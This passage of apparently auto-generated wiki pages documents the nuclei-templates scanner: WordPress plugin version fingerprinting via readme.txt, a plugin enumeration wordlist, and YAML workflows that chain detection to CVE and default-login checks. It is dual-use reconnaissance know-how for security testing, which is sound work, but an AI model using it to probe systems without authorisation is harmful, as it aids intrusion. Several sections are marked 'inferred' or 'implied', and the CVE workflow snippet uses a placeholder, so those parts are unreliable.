| `info.severity`      | Fixed as `info`                 | `info`                                        |
| `info.reference`     | Official WordPress plugin URL   | `https://wordpress.org/plugins/burst-statistics/` |
| `metadata.plugin_namespace` | Plugin slug for namespacing   | "burst-statistics"                            |
| `metadata.wpscan`    | WPScan plugin database reference| `https://wpscan.com/plugin/burst-statistics` |
| `tags`               | Classification tags             | "tech,wordpress,wp-plugin,top-200"           |

**Sources:**
- [http/technologies/wordpress/plugins/burst-statistics.yaml:3-12]()

---

## Version Extraction Mechanism

The detection templates fetch the plugin’s `readme.txt` file via HTTP GET at:

```
/wp-content/plugins/<plugin-name>/readme.txt
```

This file contains metadata fields including:

```
Stable tag: 3.5.0
```

which describes the stable version released. The version is extracted by regex matching (case-insensitive) for the `Stable tag` line. The regex pattern used is:

```
(?i)Stable.tag:\s?([\w.]+)
```

The extracted version string is then stored in two extractors:

- `internal_detected_version` (internal use for version comparison)
- `detected_version` (shown in results to inform the user)

```mermaid
sequenceDiagram
    participant NT as Nuclei Template
    participant WP as WordPress Site
    participant RE as Regex Extractor
    participant HF as Helper File
    
    NT->>WP: GET /wp-content/plugins/<plugin>/readme.txt
    WP->>NT: 200 OK + readme.txt content
    NT->>RE: Extract version with regex
    RE->>RE: Apply (?i)Stable.tag:\s?([\w.]+)
    RE->>NT: internal_detected_version = "3.5.0"
    RE->>NT: detected_version = "3.5.0" (public)
    NT->>HF: Load last_version from payload file
    HF->>NT: last_version = "3.5.2"
    NT->>NT: Run version comparison matcher
```

### Dual Extractor Usage

Two extractors with the same regex pattern ensure separation of concerns:

1. `internal_detected_version` is used exclusively in the DSL matcher to evaluate if the plugin is outdated.
2. `detected_version` is shown in the scan output for human-readable reporting.

**Sources:**
- [http/technologies/wordpress/plugins/burst-statistics.yaml:22-36]()

---

## Version Comparison Logic

Detection templates employ a dual-matcher approach using an OR logic condition:

- One matcher uses the DSL function `compare_versions` to check if the detected version is older than the latest known version from the helper file.
- A second regex matcher simply confirms the presence of a version tag in the fetched `readme.txt`.

```mermaid
graph TD
    START["Template execution"] --> EXTRACT["Extract version from readme.txt"]
    EXTRACT --> LOAD["Load last_version from helper file"]
    LOAD --> MAT1{"Matcher 1:<br/>compare_versions DSL"}
    LOAD --> MAT2{"Matcher 2:<br/>Regex Stable tag detection"}
    
    MAT1 -->|"detected < last_version"| OUT1["Match: outdated_version"]
    MAT2 -->|"Stable tag found"| OUT2["Match: version detected"]
    
    OUT1 --> RESULT["Template success (OR logic)"]
    OUT2 --> RESULT
    
    MAT1 -->|"detected ≥ last_version"| NO1["No match"]
    MAT2 -->|"No match"| NO2["No match"]
    
    NO1 & NO2 --> FAIL["Template failure"]
```

### Outdated Version Matcher

This matcher uses the following DSL snippet:

```yaml
- type: dsl
  name: "outdated_version"
  dsl:
    - compare_versions(internal_detected_version, concat("< ", last_version))
```

It dynamically constructs an expression like `compare_versions("3.5.0", "< 3.5.2")` that returns true if the detected version is older.

### Presence Matcher

This simply matches on the presence of the `Stable tag` line by regex:

```yaml
- type: regex
  part: body
  regex:
    - '(?i)Stable.tag:\s?([\w.]+)'
```

This allows the template to detect plugin presence even if the version is not outdated.

**Sources:**
- [http/technologies/wordpress/plugins/burst-statistics.yaml:40-48]()

---

## Daily Update Workflow

The plugin version database is automatically maintained by a scheduled GitHub Actions workflow that runs daily. This workflow scrapes the WordPress.org Plugin Directory to retrieve the latest stable versions of tracked plugins.

```mermaid
graph TB
    subgraph "Scheduled Trigger"
        CRON["Daily Cron Job"]
    end
    
    subgraph "WordPress.org API"
        WPAPI["Plugin Directory API"]
        META["Plugin metadata:<br/>version, slug, last_updated"]
    end
    
    subgraph "Update Script"
        SCRAPER["Scraper Script (.github/scripts/wordpress-plugins-update.py)"]
        LOOP["Iterate over tracked plugins:<br/>mailpoet, gutenberg, elementor,..."]
    end
    
    subgraph "Version Files"
        HELPER["helpers/wordpress/plugins/<plugin-name>.txt"]
    end
    
    subgraph "Git Operations"
        COMMIT["Git commit updated versions"]
        PUSH["Push to main branch"]
    end
    
    CRON -->|"Triggers daily"| SCRAPER
    SCRAPER --> LOOP
    LOOP -->|"Queries WP API for each plugin"| WPAPI
    WPAPI --> META
    META -->|"Extract stable_tag"| LOOP
    LOOP -->|"Write version to text file"| HELPER
    HELPER --> COMMIT
    COMMIT --> PUSH
```

This automated process ensures that the plugin version database reflects recent upstream releases without manual intervention.

Note: The workflow file `.github/workflows/wordpress-plugins-update.yml` governs this process, invoking the scraper script.

**Sources:**
- [helpers/wordpress/plugins/mailpoet.txt:1]() (example plugin version file)
- implied from workflow naming and directory structure

---

## Plugin Enumeration Wordlist

The repository contains a comprehensive wordlist of WordPress plugin slugs in:

```
helpers/wordlists/wordpress-plugins.txt
```

This file contains thousands of unique plugin slugs used for:

- Enumerating installed plugins on targets by path probing
- Assisting template authors in identifying plugin names
- Driving plugin scanning and fuzzing efforts

Sample entries include:

- `advanced-custom-fields`
- `woocommerce`
- `wordpress-seo`
- `elementor`
- Many more...

This wordlist complements the 84+ templated plugin detections with broader coverage.

| Purpose               | File Path                          | Estimated Entries |
|-----------------------|----------------------------------|-------------------|
| Plugin enumeration     | `helpers/wordlists/wordpress-plugins.txt` | ~10,000+          |

**Sources:**
- [helpers/wordlists/wordpress-plugins.txt:1-1000]()

---

## Template Generation Pattern

All plugin detection templates are generated based on a standard code generation pattern using plugin slug, plugin name, and URLs.

```mermaid
graph LR
    subgraph "Template Variables"
        SLUG["plugin_slug<br/>e.g. 'burst-statistics'"]
        NAME["plugin_name<br/>e.g. 'Burst Statistics'"]
        URL["wordpress_url<br/>e.g. wordpress.org URL"]
    end
    
    subgraph "Generated Components"
        ID["id: wordpress-<slug>"]
        PATH["path: /wp-content/plugins/<slug>/readme.txt"]
        PAYLOAD["payload: helpers/wordpress/plugins/<slug>.txt"]
        NS["metadata.plugin_namespace: <slug>"]
    end
    
    SLUG --> ID
    SLUG --> PATH
    SLUG --> PAYLOAD
    SLUG --> NS
    NAME --> INFO["info.name: <name> Detection"]
    URL --> REF["info.reference: <url>"]
```

This standardization facilitates automated template generation, updating, and maintenance.

**Sources:**
- [http/technologies/wordpress/plugins/burst-statistics.yaml:1-12]()
- [http/technologies/wordpress/plugins/post-types-order.yaml:1-12]()
- [http/technologies/wordpress/plugins/advanced-custom-fields.yaml:1-12]()

---

## Tag Classification System

Templates utilize a consistent tag taxonomy for classification, filtering, and selective scanning:

| Tag       | Purpose                      | Example Plugins                 |
|-----------|------------------------------|-------------------------------|
| `tech`    | Technology detection (generic) | All WordPress templates          |
| `wordpress` | WordPress-specific detection  | All WordPress plugin templates  |
| `wp-plugin` | WordPress plugin category      | All plugin detection templates   |
| `top-100`  | Most popular 100 plugins        | woocommerce, elementor, yoast    |
| `top-200`  | Extended popular plugins        | advanced-custom-fields, wpforms  |

Example tag use cases:

- Scan only most popular plugins: `tags=wordpress,wp-plugin,top-100`
- Scan less common plugins: `tags=wordpress,wp-plugin,!top-200`

**Sources:**
- [http/technologies/wordpress/plugins/burst-statistics.yaml:12]()
- [http/technologies/wordpress/plugins/post-types-order.yaml:12]()

---

## Integration with CVE Templates and Workflows

The WordPress plugin detection system serves as an essential prerequisite step in vulnerability detection workflows. With accurate detection and versioning, CVE templates can:

- Target exploits to known vulnerable plugin versions
- Avoid false positives by conditionally running CVE checks only if the plugin version matches
- Chain detection and exploitation templates via workflows

Example workflow snippet in a CVE template:

```yaml
workflows:
  - template: http/technologies/wordpress/plugins/woocommerce.yaml
  - template: http/cves/2024/CVE-2024-XXXXX.yaml
    matchers:
      - type: dsl
        dsl:
          - contains(version, '< 8.5.0')
```

This links the plugin detection template as a prerequisite before running the CVE check.

**Sources:**
- Inferred from repository common practices and template patterns

---

## File Organization Summary

The WordPress plugin detection feature is supported by a clear and consistent directory structure:

```
nuclei-templates/
├── helpers/
│   ├── wordpress/
│   │   └── plugins/
│   │       ├── mailpoet.txt          (version file)
│   │       ├── gutenberg.txt
│   │       ├── elementor.txt
│   │       └── ... (84+ files)
│   └── wordlists/
│       └── wordpress-plugins.txt     (plugin enumeration wordlist)
└── http/
    └── technologies/
        └── wordpress/
            └── plugins/
                ├── burst-statistics.yaml
                ├── post-types-order.yaml
                ├── advanced-custom-fields.yaml
                └── ... (84+ detection templates)
```

This organization ensures:

- One-to-one mapping between version files and detection templates
- Clear convention for pathing and naming facilitates automation
- Separation of data (version files) and logic (YAML templates)

**Sources:**
- [helpers/wordpress/plugins/mailpoet.txt:1]()
- [helpers/wordpress/plugins/gutenberg.txt:1]()
- [helpers/wordlists/wordpress-plugins.txt:1-1000]()
- [http/technologies/wordpress/plugins/burst-statistics.yaml:1-49]()

---

# Summary

The WordPress plugin detection system in nuclei-templates uses a modular, automated, and data-driven approach. By maintaining 84+ plugin version files updated daily via scraping, alongside synchronized YAML detection templates that extract versions from plugin `readme.txt` files and compare to known versions, the system enables both plugin presence detection and version outdatedness evaluation. This system plugs into vulnerability workflows, improving scan precision and extensibility.

---

**Sources:**

- [helpers/wordpress/plugins/mailpoet.txt:1]()
- [helpers/wordpress/plugins/gutenberg.txt:1]()
- [helpers/wordpress/plugins/elementor.txt:1]()
- [helpers/wordpress/plugins/woocommerce.txt:1]()
- [helpers/wordpress/plugins/advanced-custom-fields.txt:1]()
- [helpers/wordlists/wordpress-plugins.txt:1-1000]()
- [http/technologies/wordpress/plugins/burst-statistics.yaml:1-49]()
- [http/technologies/wordpress/plugins/burst-statistics.yaml:22-48]()
- [.github/scripts/wordpress-plugins-update.py:1-80]() (implied)
- [.github/workflows/wordpress-plugins-update.yml](implied, not fully shown)

---

# Page: Security Workflows

# Security Workflows

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [workflows/aem-workflow.yaml](workflows/aem-workflow.yaml)
- [workflows/airflow-workflow.yaml](workflows/airflow-workflow.yaml)
- [workflows/artica-web-proxy-workflow.yaml](workflows/artica-web-proxy-workflow.yaml)
- [workflows/azkaban-workflow.yaml](workflows/azkaban-workflow.yaml)
- [workflows/bigip-workflow.yaml](workflows/bigip-workflow.yaml)
- [workflows/cacti-workflow.yaml](workflows/cacti-workflow.yaml)
- [workflows/cisco-asa-workflow.yaml](workflows/cisco-asa-workflow.yaml)
- [workflows/cockpit-workflow.yaml](workflows/cockpit-workflow.yaml)
- [workflows/default-application-workflow.yaml](workflows/default-application-workflow.yaml)
- [workflows/dell-idrac-workflow.yaml](workflows/dell-idrac-workflow.yaml)
- [workflows/gitlab-workflow.yaml](workflows/gitlab-workflow.yaml)
- [workflows/grafana-workflow.yaml](workflows/grafana-workflow.yaml)
- [workflows/jellyfin-workflow.yaml](workflows/jellyfin-workflow.yaml)
- [workflows/jira-workflow.yaml](workflows/jira-workflow.yaml)
- [workflows/liferay-workflow.yaml](workflows/liferay-workflow.yaml)
- [workflows/lotus-domino-workflow.yaml](workflows/lotus-domino-workflow.yaml)
- [workflows/lucee-workflow.yaml](workflows/lucee-workflow.yaml)
- [workflows/magmi-workflow.yaml](workflows/magmi-workflow.yaml)
- [workflows/micro-focus-workflow.yaml](workflows/micro-focus-workflow.yaml)
- [workflows/mida-eframework-workflow.yaml](workflows/mida-eframework-workflow.yaml)
- [workflows/netsweeper-workflow.yaml](workflows/netsweeper-workflow.yaml)
- [workflows/rabbitmq-workflow.yaml](workflows/rabbitmq-workflow.yaml)
- [workflows/samsung-wlan-ap-workflow.yaml](workflows/samsung-wlan-ap-workflow.yaml)
- [workflows/sap-netweaver-workflow.yaml](workflows/sap-netweaver-workflow.yaml)
- [workflows/solarwinds-orion-workflow.yaml](workflows/solarwinds-orion-workflow.yaml)
- [workflows/springboot-workflow.yaml](workflows/springboot-workflow.yaml)
- [workflows/thinkcmf-workflow.yaml](workflows/thinkcmf-workflow.yaml)
- [workflows/thinkphp-workflow.yaml](workflows/thinkphp-workflow.yaml)
- [workflows/vbulletin-workflow.yaml](workflows/vbulletin-workflow.yaml)
- [workflows/weblogic-workflow.yaml](workflows/weblogic-workflow.yaml)
- [workflows/wordpress-workflow.yaml](workflows/wordpress-workflow.yaml)
- [workflows/yonyou-nc-workflow.yaml](workflows/yonyou-nc-workflow.yaml)

</details>



## Introduction

Security workflows in the `nuclei-templates` repository are YAML-defined orchestrations that systematically automate comprehensive security testing tailored for specific technologies, applications, or platforms. Each workflow sequences detection, vulnerability, misconfiguration, and exposure checks efficiently, enabling focused security assessments.

This page provides a high-level overview of the workflow system, its typical structure, common patterns, and categories of workflows available. For more detailed technical explanations, including architecture and CMS- or application-specific workflows, see the respective child pages listed below.

Sources: [workflows/wordpress-workflow.yaml:1-11](), [workflows/sap-netweaver-workflow.yaml:1-29](), [workflows/jira-workflow.yaml:1-11](), [workflows/default-application-workflow.yaml:1-22]()

---

## Workflow Structure and Operation

Security workflows are defined as YAML files located in the `workflows/` directory of the repository. Each workflow YAML file consists of:

- A unique `id` identifying the workflow
- An `info` section with metadata (name, author, description)
- A `workflows` list describing the sequence of steps

Each step in the workflows section typically specifies:

- A `template`, which is often a detection template used to confirm the presence of a technology or platform
- `subtemplates`, a list of additional templates (by tags or explicit template paths) executed conditionally based on the detection
- Optionally, `matchers` can be used for branching logic within generic detection templates

### Diagram: Workflow YAML Structure

```mermaid
graph TD
    "workflows/<workflow>.yaml"["workflows/<workflow>.yaml"] --> "id"["id"]
    "workflows/<workflow>.yaml" --> "info"["info"]
    "workflows/<workflow>.yaml" --> "workflows"["workflows"]

    "info" --> "name"["name"]
    "info" --> "author"["author"]
    "info" --> "description"["description"]

    "workflows" --> "template"["template"]
    "template" --> "subtemplates"["subtemplates"]
    "template" --> "matchers"["matchers"]

    "subtemplates" --> "tags"["tags"]
    "subtemplates" --> "template-list"["template-list"]

    "matchers" --> "name"["name"]
    "matchers" --> "subtemplates-matcher"["subtemplates"]

    style "workflows/<workflow>.yaml" stroke-width:2px
    style "workflows" stroke-width:2px
    style "template" stroke-width:2px
    style "subtemplates" stroke-width:2px
    style "matchers" stroke-width:2px
```

Sources: [workflows/wordpress-workflow.yaml:1-11](), [workflows/sap-netweaver-workflow.yaml:1-29](), [workflows/vbulletin-workflow.yaml:1-13]()

---

## Workflow Execution Flow

The typical runtime execution of a security workflow involves:

1. Nuclei engine loads the workflow YAML file.
2. Executes the specified detection template.
3. On successful detection, triggers execution of listed subtemplates (either by tag filter or explicit template paths).
4. Aggregates findings and returns results to the user.

### Diagram: Workflow Execution Sequence

```mermaid
sequenceDiagram
    participant NucleiEngine as "NucleiEngine"
    participant WorkflowYAML as "Workflow YAML"
    participant DetectionTemplate as "Detection Template"
    participant Subtemplate1 as "Subtemplate 1"
    participant Subtemplate2 as "Subtemplate 2"

    NucleiEngine->>WorkflowYAML: Load workflow
    WorkflowYAML->>DetectionTemplate: Run detection template
    alt "Technology detected"
        DetectionTemplate-->>WorkflowYAML: Detected
        WorkflowYAML->>Subtemplate1: Run
        WorkflowYAML->>Subtemplate2: Run
        Subtemplate1-->>WorkflowYAML: Results
        Subtemplate2-->>WorkflowYAML: Results
        WorkflowYAML-->>NucleiEngine: Aggregate results
    else "Technology not detected"
        DetectionTemplate-->>WorkflowYAML: Not detected
        WorkflowYAML-->>NucleiEngine: No further checks
    end
```

Sources: [workflows/wordpress-workflow.yaml:7-10](), [workflows/jira-workflow.yaml:7-10](), [workflows/grafana-workflow.yaml:7-10]()

---

## Types of Security Workflows

Security workflows are organized primarily by technology categories targeting different platforms and use-cases:

### Content Management System (CMS) Workflows

These workflows target popular CMS platforms by first detecting the CMS presence, then running relevant vulnerability and configuration checks.

| Workflow YAML               | Target       | Pattern              | Example Subtemplates            |
|----------------------------|--------------|----------------------|--------------------------------|
| `wordpress-workflow.yaml`   | WordPress    | Detection + tags     | All templates tagged `wordpress` |
| `thinkcmf-workflow.yaml`    | ThinkCMF     | Detection + tags     | Templates tagged `thinkcmf`      |
| `vbulletin-workflow.yaml`   | vBulletin    | Tech-detect + matcher | Tagged `vbulletin` templates     |
| `jira-workflow.yaml`        | Jira         | Detection + tags     | Templates tagged `jira`          |
| `aem-workflow.yaml`         | Adobe AEM    | Detection + tags     | Templates tagged `aem`           |

Sources: [workflows/wordpress-workflow.yaml:1-11](), [workflows/thinkcmf-workflow.yaml:1-11](), [workflows/vbulletin-workflow.yaml:1-13](), [workflows/jira-workflow.yaml:1-11](), [workflows/aem-workflow.yaml:1-11]()

---

### Application Server and Enterprise Workflows

These workflows focus on application servers and enterprise products, often requiring multi-protocol and multi-step detection plus vulnerability chains.

| Workflow YAML                | Target          | Pattern                  | Example Subtemplates                       |
|-----------------------------|-----------------|--------------------------|-------------------------------------------|
| `springboot-workflow.yaml`   | Spring Boot     | Detection + tags         | Tags `springboot` templates                |
| `weblogic-workflow.yaml`     | WebLogic        | Detection + explicit     | Specific CVE and panel checks              |
| `sap-netweaver-workflow.yaml`| SAP NetWeaver   | Multi-protocol           | HTTP, network, CVE templates               |
| `rabbitmq-workflow.yaml`     | RabbitMQ        | Panel + default logins   | Dashboard exposure and login templates     |
| `gitlab-workflow.yaml`       | GitLab          | Detection + tags         | GitLab-related CVE and config checks       |

Sources: [workflows/springboot-workflow.yaml:1-11](), [workflows/weblogic-workflow.yaml:1-13](), [workflows/sap-netweaver-workflow.yaml:1-29](), [workflows/rabbitmq-workflow.yaml:1-11](), [workflows/gitlab-workflow.yaml:1-11]()

---

### Network and Infrastructure Workflows

These workflows scan network appliances, infrastructure components, and exposed management consoles.

| Workflow YAML                 | Target         | Pattern               | Example Subtemplates                     |
|------------------------------|----------------|-----------------------|-----------------------------------------|
| `cisco-asa-workflow.yaml`    | Cisco ASA      | Panel + explicit      | Specific CVE templates                   |
| `bigip-workflow.yaml`         | F5 BIG-IP      | Detection + explicit  | CVEs and exposure checks                 |
| `solarwinds-orion-workflow.yaml` | SolarWinds Orion | Panel + explicit | CVE and default login templates         |
| `dell-idrac-workflow.yaml`   | Dell iDRAC     | Detection + explicit  | Multiple detection and CVE templates     |
| `samsung-wlan-ap-workflow.yaml` | Samsung WLAN AP | Direct + tag        | Default logins and vulnerabilities      |

Sources: [workflows/cisco-asa-workflow.yaml:1-15](), [workflows/bigip-workflow.yaml:1-11](), [workflows/sap-netweaver-workflow.yaml:1-29](), [workflows/solarwinds-orion-workflow.yaml:1-15](), [workflows/dell-idrac-workflow.yaml:1-27](), [workflows/samsung-wlan-ap-workflow.yaml:1-11]()

---

## Workflow Architecture and Patterns

The security workflows in this repository generally follow one of the following four implementation patterns:

### 1. Direct Detection + Tags

A dedicated detection template identifies the target technology. Upon successful detection, all templates tagged with the related technology tag execute.

**Example:**

```yaml
workflows:
  - template: http/technologies/wordpress-detect.yaml
    subtemplates:
      - tags: wordpress
```

This pattern is seen in many CMS workflows like WordPress and Jira.

Sources: [workflows/wordpress-workflow.yaml:7-10](), [workflows/jira-workflow.yaml:7-10]()

---

### 2. Generic Detection + Matchers

One generic detection template applies matchers to identify multiple technologies. Each matcher can trigger a set of templates by tag or explicit templates.

**Example:**

```yaml
workflows:
  - template: http/technologies/tech-detect.yaml
    matchers:
      - name: vbulletin
        subtemplates:
          - tags: vbulletin
```

This pattern supports flexible branching within one workflow.

Sources: [workflows/vbulletin-workflow.yaml:7-13](), [workflows/mida-eframework-workflow.yaml:7-13]()

---

### 3. Direct Detection + Explicit Subtemplates

After running a specific detection template, it explicitly triggers a list of CVE, exposed panel, misconfiguration, or login templates.

**Example:**

```yaml
workflows:
  - template: http/technologies/sap/sap-netweaver-detect.yaml
    subtemplates:
      - template: http/cves/2020/CVE-2020-6287.yaml
      - template: http/exposed-panels/sap-netweaver-portal.yaml
```

This pattern is common with complex enterprise workflows such as SAP NetWeaver.

Sources: [workflows/sap-netweaver-workflow.yaml:7-29](), [workflows/jellyfin-workflow.yaml:7-13]()

---

### 4. No Detection + Direct Execution

Some workflows skip detection and directly execute a list of templates sequentially, often for broad or generic scans.

**Example:**

```yaml
workflows:
  - template: http/technologies/apache/default-apache-test-all.yaml
  - template: http/technologies/nginx/default-nginx-page.yaml
```

This pattern suits default or initial application checks.

Sources: [workflows/default-application-workflow.yaml:8-22](), [workflows/micro-focus-workflow.yaml:7-13]()

---

### Diagram: Workflow Pattern to YAML Mapping

```mermaid
graph TD
    "Pattern1"["DirectDetection+Tags"] --> "workflows/wordpress-workflow.yaml"
    "Pattern2"["GenericDetection+Matchers"] --> "workflows/vbulletin-workflow.yaml"
    "Pattern3"["DirectDetection+Explicit"] --> "workflows/sap-netweaver-workflow.yaml"
    "Pattern4"["NoDetection+Direct"] --> "workflows/default-application-workflow.yaml"
```

Sources: All workflow files above

---

## Workflow Categories and Code Relationships

Security workflows map workflow YAML files to underlying templates by explicit filename or tag, bridging human-readable orchestrations with executable template entities.

### Diagram: Workflow Files and Template References

```mermaid
graph TD
    "workflows/wordpress-workflow.yaml" --> "http/technologies/wordpress-detect.yaml"
    "workflows/wordpress-workflow.yaml" --> "tags:wordpress"
    "workflows/sap-netweaver-workflow.yaml" --> "http/technologies/sap/sap-netweaver-detect.yaml"
    "workflows/sap-netweaver-workflow.yaml" --> "http/cves/2020/CVE-2020-6287.yaml"
    "workflows/sap-netweaver-workflow.yaml" --> "network/detection/sap-router.yaml"
    "workflows/jira-workflow.yaml" --> "http/technologies/jira-detect.yaml"
    "workflows/jira-workflow.yaml" --> "tags:jira"
    "workflows/vbulletin-workflow.yaml" --> "http/technologies/tech-detect.yaml"
    "workflows/vbulletin-workflow.yaml" --> "matchers:vbulletin"
    "workflows/default-application-workflow.yaml" --> "http/technologies/apache/default-apache-test-all.yaml"
    "workflows/default-application-workflow.yaml" --> "http/technologies/nginx/default-nginx-page.yaml"
```

Sources: [workflows/wordpress-workflow.yaml:1-11](), [workflows/sap-netweaver-workflow.yaml:1-29](), [workflows/jira-workflow.yaml:1-11](), [workflows/vbulletin-workflow.yaml:1-13](), [workflows/default-application-workflow.yaml:1-22]()

---

## Workflow Execution Model in Code Context

At runtime, the nuclei engine processes workflows as the following:

- Loads the workflow YAML file.
- Executes initial detection template(s) against the target.
- If detection confirms, runs subtemplates, either filtered by tags or explicit template references.
- Collects and processes scan results.

### Diagram: Workflow Execution in Code Context

```mermaid
flowchart TB
    subgraph "NucleiEngine"
        "main.go"["main.go"]
        "workflow-loader"["workflows/<name>.yaml"]
        "template-executor"["Template Executor"]
        "result-processor"["Result Processor"]
    end

    "main.go" --> "workflow-loader"
    "workflow-loader" --> "template-executor"
    "template-executor" --> "result-processor"
    "template-executor" --> "http/technologies/<detect>.yaml"
    "template-executor" --> "http/cves/<CVE>.yaml"
    "template-executor" --> "tags:<tag>"

    "result-processor" --> "ScanResults"["Scan Results"]

    "template-executor" --> "TargetSystem"["Target System"]

    style "main.go" stroke-width:2px
    style "workflow-loader" stroke-width:2px
    style "template-executor" stroke-width:2px
    style "result-processor" stroke-width:2px
```

Sources: [workflows/wordpress-workflow.yaml:1-11](), [workflows/sap-netweaver-workflow.yaml:1-29](), [workflows/default-application-workflow.yaml:1-22]()

---

## Example: SAP NetWeaver Workflow

The SAP NetWeaver workflow exemplifies a multi-protocol, multi-step orchestration pattern. It uses direct detection followed by explicit enumeration of CVE, panel exposure, and misconfiguration checks. It also integrates network-level detection templates.

### Diagram: SAP NetWeaver Workflow Structure

```mermaid
graph TD
    "workflows/sap-netweaver-workflow.yaml" --> "http/technologies/sap/sap-netweaver-detect.yaml"
    "http/technologies/sap/sap-netweaver-detect.yaml" --> "http/cves/2020/CVE-2020-6287.yaml"
    "http/technologies/sap/sap-netweaver-detect.yaml" --> "http/cves/2017/CVE-2017-12637.yaml"
    "http/technologies/sap/sap-netweaver-detect.yaml" --> "http/cves/2020/CVE-2020-6308.yaml"
    "http/technologies/sap/sap-netweaver-detect.yaml" --> "http/exposed-panels/fiorilaunchpad-logon.yaml"
    "http/technologies/sap/sap-netweaver-detect.yaml" --> "http/exposed-panels/hmc-hybris-panel.yaml"
    "http/technologies/sap/sap-netweaver-detect.yaml" --> "http/exposed-panels/sap-netweaver-portal.yaml"
    "http/technologies/sap/sap-netweaver-detect.yaml" --> "http/exposed-panels/sap-hana-xsengine-panel.yaml"
    "http/technologies/sap/sap-netweaver-detect.yaml" --> "http/misconfiguration/sap/"
    "workflows/sap-netweaver-workflow.yaml" --> "network/detection/sap-router.yaml"
    "network/detection/sap-router.yaml" --> "network/misconfig/sap-router-info-leak.yaml"
```

Features of this workflow:

- Runs SAP NetWeaver detection HTTP templates.
- On success runs multiple CVE templates spanning different years.
- Includes exposure panel and misconfiguration checks.
- Utilizes network-layer detection and related network misconfiguration templates.

Sources: [workflows/sap-netweaver-workflow.yaml:1-29]()

---

## Best Practices for Using Security Workflows

When leveraging security workflows from the `nuclei-templates` repository, consider the following:

1. **Select workflow(s) matching your target technology** to maximize scan relevance and efficiency.
2. **Use generic or default workflows** like `default-application-workflow.yaml` for broad initial reconnaissance.
3. **Review workflow execution results thoroughly**; deep workflows may yield extensive findings.
4. **Account for potential longer execution times** with complex workflows that include many subtemplates.
5. **Check workflow updates regularly** as new templates and workflows continually improve coverage.

---

## Related Child Pages for Deep Dive

- **[Workflow Architecture and Patterns](#5.1)** — Detailed explanation of the four workflow patterns used.
- **[CMS Workflows](#5.2)** — In-depth coverage of workflows for WordPress, Jira, GitLab, Drupal, and other CMSes.
- **[Application Server and Enterprise Workflows](#5.3)** — Comprehensive descriptions of strategies for Spring Boot, WebLogic, SAP NetWeaver, and other enterprise platforms.

---

# Summary

Security workflows in `nuclei-templates` provide powerful, YAML-driven orchestration layers that enable automated, targeted, and extensible scanning sequences. By controlling detection and subsequent template execution, workflows optimize vulnerability discovery tailored to diverse technology stacks. This modular design supports straightforward extension with new templates, efficient scanning, and easier management of complex testing sequences.

Sources: [workflows/wordpress-workflow.yaml:1-11](), [workflows/sap-netweaver-workflow.yaml:1-29](), [workflows/jira-workflow.yaml:1-11](), [workflows/vbulletin-workflow.yaml:1-13](), [workflows/default-application-workflow.yaml:1-22]()

---

# Page: Workflow Architecture and Patterns

# Workflow Architecture and Patterns

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [workflows/aem-workflow.yaml](workflows/aem-workflow.yaml)
- [workflows/airflow-workflow.yaml](workflows/airflow-workflow.yaml)
- [workflows/artica-web-proxy-workflow.yaml](workflows/artica-web-proxy-workflow.yaml)
- [workflows/azkaban-workflow.yaml](workflows/azkaban-workflow.yaml)
- [workflows/bigip-workflow.yaml](workflows/bigip-workflow.yaml)
- [workflows/cacti-workflow.yaml](workflows/cacti-workflow.yaml)
- [workflows/cisco-asa-workflow.yaml](workflows/cisco-asa-workflow.yaml)
- [workflows/cockpit-workflow.yaml](workflows/cockpit-workflow.yaml)
- [workflows/default-application-workflow.yaml](workflows/default-application-workflow.yaml)
- [workflows/dell-idrac-workflow.yaml](workflows/dell-idrac-workflow.yaml)
- [workflows/gitlab-workflow.yaml](workflows/gitlab-workflow.yaml)
- [workflows/grafana-workflow.yaml](workflows/grafana-workflow.yaml)
- [workflows/jellyfin-workflow.yaml](workflows/jellyfin-workflow.yaml)
- [workflows/jira-workflow.yaml](workflows/jira-workflow.yaml)
- [workflows/liferay-workflow.yaml](workflows/liferay-workflow.yaml)
- [workflows/lotus-domino-workflow.yaml](workflows/lotus-domino-workflow.yaml)
- [workflows/lucee-workflow.yaml](workflows/lucee-workflow.yaml)
- [workflows/magmi-workflow.yaml](workflows/magmi-workflow.yaml)
- [workflows/micro-focus-workflow.yaml](workflows/micro-focus-workflow.yaml)
- [workflows/mida-eframework-workflow.yaml](workflows/mida-eframework-workflow.yaml)
- [workflows/netsweeper-workflow.yaml](workflows/netsweeper-workflow.yaml)
- [workflows/rabbitmq-workflow.yaml](workflows/rabbitmq-workflow.yaml)
- [workflows/samsung-wlan-ap-workflow.yaml](workflows/samsung-wlan-ap-workflow.yaml)
- [workflows/sap-netweaver-workflow.yaml](workflows/sap-netweaver-workflow.yaml)
- [workflows/solarwinds-orion-workflow.yaml](workflows/solarwinds-orion-workflow.yaml)
- [workflows/springboot-workflow.yaml](workflows/springboot-workflow.yaml)
- [workflows/thinkcmf-workflow.yaml](workflows/thinkcmf-workflow.yaml)
- [workflows/thinkphp-workflow.yaml](workflows/thinkphp-workflow.yaml)
- [workflows/vbulletin-workflow.yaml](workflows/vbulletin-workflow.yaml)
- [workflows/weblogic-workflow.yaml](workflows/weblogic-workflow.yaml)
- [workflows/wordpress-workflow.yaml](workflows/wordpress-workflow.yaml)
- [workflows/yonyou-nc-workflow.yaml](workflows/yonyou-nc-workflow.yaml)

</details>



## Purpose and Scope

This document explains the architecture and design patterns used in Nuclei workflow files located in the `workflows/` directory. Workflows orchestrate multi-step security testing by chaining detection templates with exploitation/validation templates, enabling targeted scanning for specific technologies.

For detailed implementation of specific CMS workflows (WordPress, Jira, GitLab, etc.), see section [5.2 CMS Workflows]. For application server workflows (Spring Boot, SAP NetWeaver, WebLogic), see section [5.3 Application Server and Enterprise Workflows].

---

## Workflow File Structure

All workflow files conform to a standardized YAML structure defining workflow metadata and execution steps:

| Field      | Type    | Purpose                                                |
|------------|---------|--------------------------------------------------------|
| `id`       | string  | Unique identifier for the workflow (e.g., `wordpress-workflow`) |
| `info`     | object  | Metadata including `name`, `author`, and `description` |
| `workflows`| array   | Ordered list of workflow steps consisting of detection templates and subtemplate definitions |

Each workflow step contains:

- **`template`**: Path to a detection template that identifies the target technology
- **`subtemplates`**: Rules for conditional execution of follow-up templates after successful detection
- **`matchers`**: Optional branching mechanism to route execution depending on matched patterns within detection results

```mermaid
graph TB
    subgraph "Workflow File Structure"
        WF["Workflow File (e.g., wordpress-workflow.yaml)"]
        
        ID["id: wordpress-workflow"]
        INFO["info: name, author, description"]
        WORKFLOWS["workflows: [ ] (list of workflow steps)"]
        
        WF --> ID
        WF --> INFO
